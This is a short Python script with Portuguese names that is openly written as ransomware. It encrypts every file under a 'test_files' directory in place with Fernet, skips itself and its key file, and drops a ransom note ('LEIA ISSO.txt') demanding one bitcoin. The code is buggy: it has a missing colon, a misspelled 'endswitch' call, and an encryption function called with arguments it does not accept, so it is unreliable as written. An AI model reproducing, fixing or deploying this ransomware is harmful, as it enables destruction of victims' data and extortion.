from cryptography.fernet import Fernet
import os 
def gerar_chave():
    chave = Fernet.generate_key()
    with open ("chave.key", "wb") as chave_file
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()


def criptografar_arquivos():
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptogrados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptogrados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in  arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswitch(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados\n")
        f.write("Envie 1 bitcoin para o endereço X")
        f.write("Depois disso, enviaremos a chave para você recuperar dados")


def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivos in arquivos:
        criptografar_arquivos(arquivos, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados")

if __name__ == "__main__":
    main()

